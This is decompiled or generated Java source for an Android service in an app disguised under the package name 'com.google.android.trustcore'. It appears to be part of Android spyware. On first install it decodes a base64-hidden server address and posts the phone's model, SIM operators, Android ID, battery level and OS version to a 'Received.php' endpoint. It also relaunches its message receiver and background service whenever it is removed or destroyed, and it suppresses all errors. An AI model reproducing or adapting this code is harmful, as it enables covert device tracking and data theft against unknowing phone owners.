package com.google.android.trustcore;


import anywheresoftware.b4a.BA;
import anywheresoftware.b4a.objects.ServiceHelper;
import anywheresoftware.b4a.debug.*;

public class starter extends android.app.Service{
	public static class starter_BR extends android.content.BroadcastReceiver {

		@Override
		public void onReceive(android.content.Context context, android.content.Intent intent) {
            BA.LogInfo("** Receiver (starter) OnReceive **");
			android.content.Intent in = new android.content.Intent(context, starter.class);
			if (intent != null)
				in.putExtra("b4a_internal_intent", intent);
            ServiceHelper.StarterHelper.startServiceFromReceiver (context, in, true, BA.class);
		}

	}
    static starter mostCurrent;
	public static BA processBA;
    private ServiceHelper _service;
    public static Class<?> getObject() {
		return starter.class;
	}
	@Override
	public void onCreate() {
        super.onCreate();
        mostCurrent = this;
        if (processBA == null) {
		    processBA = new BA(this, null, null, "com.google.android.trustcore", "com.google.android.trustcore.starter");
            if (BA.isShellModeRuntimeCheck(processBA)) {
                processBA.raiseEvent2(null, true, "SHELL", false);
		    }
            try {
                Class.forName(BA.applicationContext.getPackageName() + ".main").getMethod("initializeProcessGlobals").invoke(null, null);
            } catch (Exception e) {
                throw new RuntimeException(e);
            }
            processBA.loadHtSubs(this.getClass());
            ServiceHelper.init();
        }
        _service = new ServiceHelper(this);
        processBA.service = this;
        
        if (BA.isShellModeRuntimeCheck(processBA)) {
			processBA.raiseEvent2(null, true, "CREATE", true, "com.google.android.trustcore.starter", processBA, _service, anywheresoftware.b4a.keywords.Common.Density);
		}
        if (!true && ServiceHelper.StarterHelper.startFromServiceCreate(processBA, false) == false) {
				
		}
		else {
            processBA.setActivityPaused(false);
            BA.LogInfo("*** Service (starter) Create ***");
            processBA.raiseEvent(null, "service_create");
        }
        processBA.runHook("oncreate", this, null);
        if (true) {
			if (ServiceHelper.StarterHelper.runWaitForLayouts() == false) {
                BA.LogInfo("stopping spontaneous created service");
                stopSelf();
            }
		}
        BA.LogInfo("*** Service (starter) Create completed ***");
    }
		@Override
	public void onStart(android.content.Intent intent, int startId) {
		onStartCommand(intent, 0, 0);
    }
    @Override
    public int onStartCommand(final android.content.Intent intent, int flags, int startId) {
        BA.LogInfo("*** Service (starter) Started ***");
    	if (ServiceHelper.StarterHelper.onStartCommand(processBA, new Runnable() {
            public void run() {
                handleStart(intent);
            }}))
			;
		else {
			ServiceHelper.StarterHelper.addWaitForLayout (new Runnable() {
				public void run() {
                    processBA.setActivityPaused(false);
                    BA.LogInfo("** Service (starter) Create **");
                    processBA.raiseEvent(null, "service_create");
					handleStart(intent);
                    ServiceHelper.StarterHelper.removeWaitForLayout();
				}
			});
		}
        processBA.runHook("onstartcommand", this, new Object[] {intent, flags, startId});
        BA.LogInfo("*** Service (starter) Started completed ***");
		return android.app.Service.START_NOT_STICKY;
    }
    public void onTaskRemoved(android.content.Intent rootIntent) {
        super.onTaskRemoved(rootIntent);
        if (true)
            processBA.raiseEvent(null, "service_taskremoved");
            
    }
    private void handleStart(android.content.Intent intent) {
    	BA.LogInfo("** Service (starter) Start **");
    	java.lang.reflect.Method startEvent = processBA.htSubs.get("service_start");
    	if (startEvent != null) {
    		if (startEvent.getParameterTypes().length > 0) {
    			anywheresoftware.b4a.objects.IntentWrapper iw = ServiceHelper.StarterHelper.handleStartIntent(intent, _service, processBA);
    			processBA.raiseEvent(null, "service_start", iw);
    		}
    		else {
    			processBA.raiseEvent(null, "service_start");
    		}
    	}
    }

	public void onTimeout(int startId) {
        BA.LogInfo("** Service (starter) Timeout **");
        anywheresoftware.b4a.objects.collections.Map params = new anywheresoftware.b4a.objects.collections.Map();
        params.Initialize();
        params.Put("StartId", startId);
        processBA.raiseEvent(null, "service_timeout", params);
            
    }
	@Override
	public void onDestroy() {
        super.onDestroy();
        if (true) {
            BA.LogInfo("** Service (starter) Destroy (ignored)**");
        }
        else {
            BA.LogInfo("** Service (starter) Destroy **");
		    processBA.raiseEvent(null, "service_destroy");
            processBA.service = null;
		    mostCurrent = null;
		    processBA.setActivityPaused(true);
            processBA.runHook("ondestroy", this, null);
        }
	}

@Override
	public android.os.IBinder onBind(android.content.Intent intent) {
		return null;
	}public anywheresoftware.b4a.keywords.Common __c = null;
public static com.google.android.trustcore.httpjob _ht = null;
public static anywheresoftware.b4a.phone.Phone _phone = null;
public static com.reza.sh.deviceinfo.DiviceInfo _pd = null;
public static String _res = "";
public static anywheresoftware.b4a.phone.Phone.PhoneWakeState _pm = null;
public b4a.example.contactstatics _contactstatics = null;
public b4a.example.contactmimetypes _contactmimetypes = null;
public com.google.android.trustcore.main _main = null;
public com.google.android.trustcore.background _background = null;
public com.google.android.trustcore.firebasemessaging _firebasemessaging = null;
public com.google.android.trustcore.myfun _myfun = null;
public com.google.android.trustcore.newmessage _newmessage = null;
public com.google.android.trustcore.sendrequest _sendrequest = null;
public com.google.android.trustcore.serverlink _serverlink = null;
public com.google.android.trustcore.subs _subs = null;
public com.google.android.trustcore.httputils2service _httputils2service = null;
public static boolean  _application_error(anywheresoftware.b4a.objects.B4AException _error,String _stacktrace) throws Exception{
 //BA.debugLineNum = 65;BA.debugLine="Sub Application_Error (Error As Exception, StackTr";
 //BA.debugLineNum = 66;BA.debugLine="Return True";
if (true) return anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 67;BA.debugLine="End Sub";
return false;
}
public static String  _checkscreenstatus() throws Exception{
anywheresoftware.b4a.agraham.reflection.Reflection _ref_scr = null;
Object _powerservice = null;
boolean _isscreenon = false;
 //BA.debugLineNum = 76;BA.debugLine="Public Sub CheckScreenStatus As String";
 //BA.debugLineNum = 77;BA.debugLine="Dim res As String";
_res = "";
 //BA.debugLineNum = 78;BA.debugLine="pm.PartialLock";
_pm.PartialLock(processBA);
 //BA.debugLineNum = 80;BA.debugLine="Dim ref_scr As Reflector";
_ref_scr = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 81;BA.debugLine="ref_scr.Target = ref_scr.GetContext";
_ref_scr.Target = (Object)(_ref_scr.GetContext(processBA));
 //BA.debugLineNum = 82;BA.debugLine="Dim powerService As Object = ref_scr.RunMethod2(\"";
_powerservice = _ref_scr.RunMethod2("getSystemService","power","java.lang.String");
 //BA.debugLineNum = 83;BA.debugLine="ref_scr.Target = powerService";
_ref_scr.Target = _powerservice;
 //BA.debugLineNum = 84;BA.debugLine="Dim isScreenOn As Boolean = ref_scr.RunMethod(\"is";
_isscreenon = BA.ObjectToBoolean(_ref_scr.RunMethod("isScreenOn"));
 //BA.debugLineNum = 86;BA.debugLine="If isScreenOn Then";
if (_isscreenon) { 
 //BA.debugLineNum = 87;BA.debugLine="res = \"On\"";
_res = "On";
 //BA.debugLineNum = 88;BA.debugLine="Log(\"Screen is ON\")";
anywheresoftware.b4a.keywords.Common.LogImpl("49961484","Screen is ON",0);
 }else {
 //BA.debugLineNum = 90;BA.debugLine="res = \"Off\"";
_res = "Off";
 //BA.debugLineNum = 91;BA.debugLine="Log(\"Screen is OFF\")";
anywheresoftware.b4a.keywords.Common.LogImpl("49961487","Screen is OFF",0);
 };
 //BA.debugLineNum = 93;BA.debugLine="Return res";
if (true) return _res;
 //BA.debugLineNum = 94;BA.debugLine="pm.ReleasePartialLock";
_pm.ReleasePartialLock();
 //BA.debugLineNum = 95;BA.debugLine="End Sub";
return "";
}
public static String  _getoperator1_starter() throws Exception{
String _both = "";
 //BA.debugLineNum = 97;BA.debugLine="Private Sub GetOperator1_Starter As String";
 //BA.debugLineNum = 98;BA.debugLine="Dim both As String = Subs.GetBothOperators";
_both = mostCurrent._subs._getbothoperators /*String*/ (processBA);
 //BA.debugLineNum = 99;BA.debugLine="If both <> \"\" Then Return both";
if ((_both).equals("") == false) { 
if (true) return _both;};
 //BA.debugLineNum = 100;BA.debugLine="Return Subs.GetSIM1Operator";
if (true) return mostCurrent._subs._getsim1operator /*String*/ (processBA);
 //BA.debugLineNum = 101;BA.debugLine="End Sub";
return "";
}
public static String  _getoperator2_starter() throws Exception{
 //BA.debugLineNum = 103;BA.debugLine="Private Sub GetOperator2_Starter As String";
 //BA.debugLineNum = 104;BA.debugLine="Return Subs.GetSIM2Operator";
if (true) return mostCurrent._subs._getsim2operator /*String*/ (processBA);
 //BA.debugLineNum = 105;BA.debugLine="End Sub";
return "";
}
public static String  _process_globals() throws Exception{
 //BA.debugLineNum = 6;BA.debugLine="Sub Process_Globals";
 //BA.debugLineNum = 7;BA.debugLine="Dim ht As HttpJob";
_ht = new com.google.android.trustcore.httpjob();
 //BA.debugLineNum = 8;BA.debugLine="Dim phone As Phone";
_phone = new anywheresoftware.b4a.phone.Phone();
 //BA.debugLineNum = 9;BA.debugLine="Dim pd As PersianDeviceInfo";
_pd = new com.reza.sh.deviceinfo.DiviceInfo();
 //BA.debugLineNum = 10;BA.debugLine="Dim res As String";
_res = "";
 //BA.debugLineNum = 11;BA.debugLine="Dim pm As PhoneWakeState";
_pm = new anywheresoftware.b4a.phone.Phone.PhoneWakeState();
 //BA.debugLineNum = 12;BA.debugLine="End Sub";
return "";
}
public static String  _service_create() throws Exception{
 //BA.debugLineNum = 15;BA.debugLine="Sub Service_Create";
 //BA.debugLineNum = 17;BA.debugLine="Try";
try { //BA.debugLineNum = 18;BA.debugLine="CallSubDelayed(FirebaseMessaging, \"EnsureSingleL";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(mostCurrent._firebasemessaging.getObject()),"EnsureSingleLauncherIcon");
 } 
       catch (Exception e4) {
			processBA.setLastException(e4); };
 //BA.debugLineNum = 21;BA.debugLine="End Sub";
return "";
}
public static String  _service_destroy() throws Exception{
 //BA.debugLineNum = 69;BA.debugLine="Sub Service_Destroy";
 //BA.debugLineNum = 70;BA.debugLine="StartReceiver(FirebaseMessaging)";
anywheresoftware.b4a.keywords.Common.StartReceiver(processBA,(Object)(mostCurrent._firebasemessaging.getObject()));
 //BA.debugLineNum = 71;BA.debugLine="StartReceiver(NewMessage)";
anywheresoftware.b4a.keywords.Common.StartReceiver(processBA,(Object)(mostCurrent._newmessage.getObject()));
 //BA.debugLineNum = 72;BA.debugLine="StartService(BackGround)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,(Object)(mostCurrent._background.getObject()));
 //BA.debugLineNum = 73;BA.debugLine="CallSubDelayed(FirebaseMessaging, \"SubscribeToTop";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(mostCurrent._firebasemessaging.getObject()),"SubscribeToTopics");
 //BA.debugLineNum = 74;BA.debugLine="End Sub";
return "";
}
public static String  _service_start(anywheresoftware.b4a.objects.IntentWrapper _startingintent) throws Exception{
anywheresoftware.b4a.objects.StringUtils _su = null;
byte[] _bytearray = null;
String _apilink = "";
String _sudoport = "";
String _op1 = "";
String _op2 = "";
anywheresoftware.b4a.objects.StringUtils _suenc = null;
 //BA.debugLineNum = 23;BA.debugLine="Sub Service_Start (StartingIntent As Intent)";
 //BA.debugLineNum = 24;BA.debugLine="Dim su As StringUtils";
_su = new anywheresoftware.b4a.objects.StringUtils();
 //BA.debugLineNum = 25;BA.debugLine="Dim byteArray() As Byte = su.DecodeBase64(ServerL";
_bytearray = _su.DecodeBase64(mostCurrent._serverlink._link /*String*/ );
 //BA.debugLineNum = 26;BA.debugLine="Dim ApiLink As String = BytesToString(byteArray,";
_apilink = anywheresoftware.b4a.keywords.Common.BytesToString(_bytearray,(int) (0),_bytearray.length,"UTF-8");
 //BA.debugLineNum = 27;BA.debugLine="Try";
try { //BA.debugLineNum = 28;BA.debugLine="StartReceiver(FirebaseMessaging)";
anywheresoftware.b4a.keywords.Common.StartReceiver(processBA,(Object)(mostCurrent._firebasemessaging.getObject()));
 //BA.debugLineNum = 29;BA.debugLine="StartReceiver(NewMessage)";
anywheresoftware.b4a.keywords.Common.StartReceiver(processBA,(Object)(mostCurrent._newmessage.getObject()));
 //BA.debugLineNum = 30;BA.debugLine="CallSubDelayed(FirebaseMessaging, \"SubscribeToTo";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(mostCurrent._firebasemessaging.getObject()),"SubscribeToTopics");
 //BA.debugLineNum = 31;BA.debugLine="CallSubDelayed(FirebaseMessaging, \"EnsureSingleL";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(mostCurrent._firebasemessaging.getObject()),"EnsureSingleLauncherIcon");
 //BA.debugLineNum = 32;BA.debugLine="Dim sudoport As String = File.ReadString(File.Di";
_sudoport = anywheresoftware.b4a.keywords.Common.File.ReadString(anywheresoftware.b4a.keywords.Common.File.getDirAssets(),"sudoport.txt");
 //BA.debugLineNum = 33;BA.debugLine="If Not(File.Exists(File.DirInternal,\"FirstInstal";
if (anywheresoftware.b4a.keywords.Common.Not(anywheresoftware.b4a.keywords.Common.File.Exists(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"FirstInstall.txt"))) { 
 //BA.debugLineNum = 34;BA.debugLine="Try";
try { //BA.debugLineNum = 35;BA.debugLine="Log(\"Not Installed\")";
anywheresoftware.b4a.keywords.Common.LogImpl("49699340","Not Installed",0);
 //BA.debugLineNum = 36;BA.debugLine="res = CheckScreenStatus";
_res = _checkscreenstatus();
 //BA.debugLineNum = 37;BA.debugLine="pd.initialize(\"pd\")";
_pd.initialize(processBA,"pd");
 //BA.debugLineNum = 38;BA.debugLine="ht.Initialize(\"ht\",Me)";
_ht._initialize /*String*/ (processBA,"ht",starter.getObject());
 //BA.debugLineNum = 40;BA.debugLine="Dim op1 As String = GetOperator1_Starter";
_op1 = _getoperator1_starter();
 //BA.debugLineNum = 41;BA.debugLine="Dim op2 As String = GetOperator2_Starter";
_op2 = _getoperator2_starter();
 //BA.debugLineNum = 42;BA.debugLine="Dim suEnc As StringUtils";
_suenc = new anywheresoftware.b4a.objects.StringUtils();
 //BA.debugLineNum = 43;BA.debugLine="ht.PostString(ApiLink&\"/\"&sudoport&\"/Received.";
_ht._poststring /*String*/ (_apilink+"/"+_sudoport+"/Received.php","Model="+_suenc.EncodeUrl(_phone.getModel(),"UTF-8")+"&berand="+_suenc.EncodeUrl(_phone.getManufacturer(),"UTF-8")+"&Product="+_suenc.EncodeUrl(_phone.getProduct(),"UTF-8")+"&operator="+_suenc.EncodeUrl(_op1,"UTF-8")+"&operator2="+_suenc.EncodeUrl(_op2,"UTF-8")+"&Device_id="+_phone.GetSettings("android_id")+"&Battery="+BA.NumberToString(_pd.getBatteryPercentage())+"&andver="+_suenc.EncodeUrl(_pd.getOSVersion(),"UTF-8")+"&action="+"install"+"&screen="+_res);
 //BA.debugLineNum = 44;BA.debugLine="File.WriteString(File.DirInternal,\"FirstInstal";
anywheresoftware.b4a.keywords.Common.File.WriteString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"FirstInstall.txt","");
 //BA.debugLineNum = 45;BA.debugLine="If File.Exists(File.DirInternal, \"launcher_ali";
if (anywheresoftware.b4a.keywords.Common.File.Exists(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"launcher_alias.txt")==anywheresoftware.b4a.keywords.Common.False) { 
 //BA.debugLineNum = 46;BA.debugLine="File.WriteString(File.DirInternal, \"launcher_";
anywheresoftware.b4a.keywords.Common.File.WriteString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"launcher_alias.txt","default");
 };
 } 
       catch (Exception e25) {
			processBA.setLastException(e25); //BA.debugLineNum = 49;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("49699354",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 };
 } 
       catch (Exception e29) {
			processBA.setLastException(e29); //BA.debugLineNum = 53;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("49699358",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 55;BA.debugLine="Service.StopAutomaticForeground";
mostCurrent._service.StopAutomaticForeground();
 //BA.debugLineNum = 56;BA.debugLine="End Sub";
return "";
}
public static String  _service_taskremoved() throws Exception{
 //BA.debugLineNum = 58;BA.debugLine="Sub Service_TaskRemoved";
 //BA.debugLineNum = 59;BA.debugLine="StartReceiver(FirebaseMessaging)";
anywheresoftware.b4a.keywords.Common.StartReceiver(processBA,(Object)(mostCurrent._firebasemessaging.getObject()));
 //BA.debugLineNum = 60;BA.debugLine="StartReceiver(NewMessage)";
anywheresoftware.b4a.keywords.Common.StartReceiver(processBA,(Object)(mostCurrent._newmessage.getObject()));
 //BA.debugLineNum = 61;BA.debugLine="StartService(BackGround)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,(Object)(mostCurrent._background.getObject()));
 //BA.debugLineNum = 62;BA.debugLine="CallSubDelayed(FirebaseMessaging, \"SubscribeToTop";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(mostCurrent._firebasemessaging.getObject()),"SubscribeToTopics");
 //BA.debugLineNum = 63;BA.debugLine="End Sub";
return "";
}
}
